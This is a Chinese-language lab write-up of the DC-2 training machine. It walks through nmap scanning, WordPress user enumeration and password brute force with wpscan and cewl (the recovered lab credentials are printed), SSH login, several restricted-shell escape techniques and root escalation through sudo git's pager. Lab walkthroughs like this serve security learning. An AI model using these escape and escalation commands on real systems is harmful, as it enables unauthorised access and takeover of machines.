## 一：先找IP，扫描C段：

```
nmap -sn 192.168.246.0/24
```

得到IP为192.168.246.170

![image-20261123105901445](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123105901445.png)

## 二：扫描端口：

```
nmap -sC -sV 192.168.158.130 # 默认脚本 + 版本
nmap -p- -min-rate 5000 192.168.158.130 # 全端口，五千包/秒
nmap -sV --version-all 192.168.158.130 # 把所有版本探针都试一遍，慢但准
```

![image-20261123110042117](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123110042117.png)

```
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.4.10 ((Debian))
7744/tcp open  ssh     OpenSSH 6.7p1 Debian 5+deb8u7 (protocol 2.0)
MAC Address: 00:0C:29:3F:28:A9 (VMware)
```

## 三：访问：

在浏览器浏览一下这个端口，看不了![image-20261123111204657](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123111204657.png)

发现这个IP直接跳转到了dc-2

```bash
因为站点会跳转到 `dc-2`，不解析的话无法访问：
linux：
sudo vim /etc/hosts 
# 在文件末尾添加（IP 换成你的靶机实际 IP） 
192.168.x.x  dc-2
```

```
Windows：
C:\Windows\System32\drivers\etc\hosts
修改：192.168.x.x  dc-2
```

得到flag1:大意为你常用的字典可能在这里不管用，你需要用cewl来找密码。

![image-20261123155642758](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123155642758.png)

## 四：获取出用户名和密码

先用cewl来获取密码

```kali
cewl http://dc-2 -w passwd.txt
```

![image-20261123164255699](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123164255699.png)

用wpscan枚举用户名

这个wpscan不会自己写入文件，需要手动写

```
wpscan --url http://dc-2 -e u
```

linux写入操作

```
echo:
echo "admin" > user.txt(覆盖写入)
echo "tom" >> user.txt(追加写入)

print:
print "admin\ntom\njerry" > user.txt

nano file.txt:按Ctrl+X,再按Y和回车保存退出
vim file.txt:按i进入插入模式，编辑后按ESC，输入:wq保存并退出
```

![image-20261123164327323](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123164327323.png)

爆破后台密码

```
wpscan --url http://dc-2 -U user.txt -P pass.txt
```

![image-20261123164420029](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123164420029.png)

得到：

tom / parturient                                                                       
jerry / adipiscing

## 五：登录ssh

登录端口7744，无法使用web浏览器直接访问

kali上直接

```
ssh tom@192.168.246.170 -p 7744
连接
```

![image-20261123164742581](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123164742581.png)

成功连接上了，但是发现这个tom对命令有限制rbash(受限的bash)

```
rbash 防的是命令，防不住"能调用 shell 的程序"。 任何带 `:!`、`system()`、`exec` 功能的工具，都是逃逸通道
```

## 六：找绕过rbash方法

###### *一、前置：先摸清环境*

在动手前，先确认哪些命令可用：

```
ls /bin /usr/bin /usr/local/bin
```

如果 ls 也被禁，试 echo $PATH、echo $SHELL。有输出说明变量能展开，这本身就是突破口。

###### 二：逃逸方法

1. **BASH_CMDS**

```
BASH_CMDS[a]=/bin/sh;a
```

- **前提**：当前是 bash 系 shell，且允许变量赋值

2. **vi / vim 逃逸**

```
vi
```

进入后按 `Esc`，依次输入：

```
:set shell=/bin/sh
:shell
```

- **前提**：系统装了 vi 或 vim

3.find逃逸

```
find . -exec /bin/sh \; -quit
```

- **前提**：find 命令可用

- **变体**：`find . -exec /bin/bash \; -quit`

4.补PATH后直接跑

```
export PATH=$PATH:/bin:/usr/bin:/usr/local/bin
```

- **前提**：允许修改环境变量

​	成功率：中，有些 rbash 会锁死 PATH

### 逃逸后必做的动作

拿到shell后的第一件事：

```
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

否则新 shell 里 PATH 是空的，`cat`、`ls` 全都 not found

![image-20261123172714117](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123172714117.png)

大意是让我们用su切到jerry

## 七：提权

##### 先切到jerry

```
su jerry
```

输入密码

![image-20261123173106111](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123173106111.png)

可以看到现在我们的目录还是在tom

先切到jerry的目录

```
cd /home/jerry
```

##### 通过ls找到flag4

![image-20261123173225755](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123173225755.png)

flag大意为用git提权

先看看jerry有什么权限

```
sudo -l
```

![image-20261123173935944](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123173935944.png)

可以看到jerry可以免密使用root权限使用git命令

利用 git 分页器逃逸提权

```
sudo git help config
```

在 less 界面中直接输入：

```
！/bin/bash
```

![image-20261123175323599](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123175323599.png)

验证是否提权成功

```
whoami
```

![image-20261123175459847](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123175459847.png)

找最终的flag

![image-20261123175526631](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123175526631.png)

成功完成。

### 八.总结

做了两个DC系列的靶机了，从漏洞学习到这种综合靶靶机的转换让我感觉到：**只有基础知识是不行的需要结合实际的案例**，因为这种渗透测试的考虑有很多，需要我们掌握的知识也很多。这两个靶机让我学习到——渗透测试的流程：IP查询，端口服务查询，寻找服务漏洞（cms漏洞，CVE），提升权限，拿到root权限。体会到：一边测试一边学习的过程才是网络安全的总基调，因为这玩意的知识涵盖范围太广了**逼迫你必须懂的多**，要不攻略都看不懂，还有就是只要你比别人多想一步你可能就能拿到一个漏洞。



说一下这两次实验让我难受的点：真正上手了才发现自己的基础知识这么差【mysql,linux很多命令都很陌生，感觉还是用的不熟的原因，草，我竟然不知到ssh在web中连接不上，需要在bash中连接】，还是太菜了。需要熟练工具的使用啊

导航： [DC-1-工具拓展.pdf](DC-1-工具拓展.pdf) 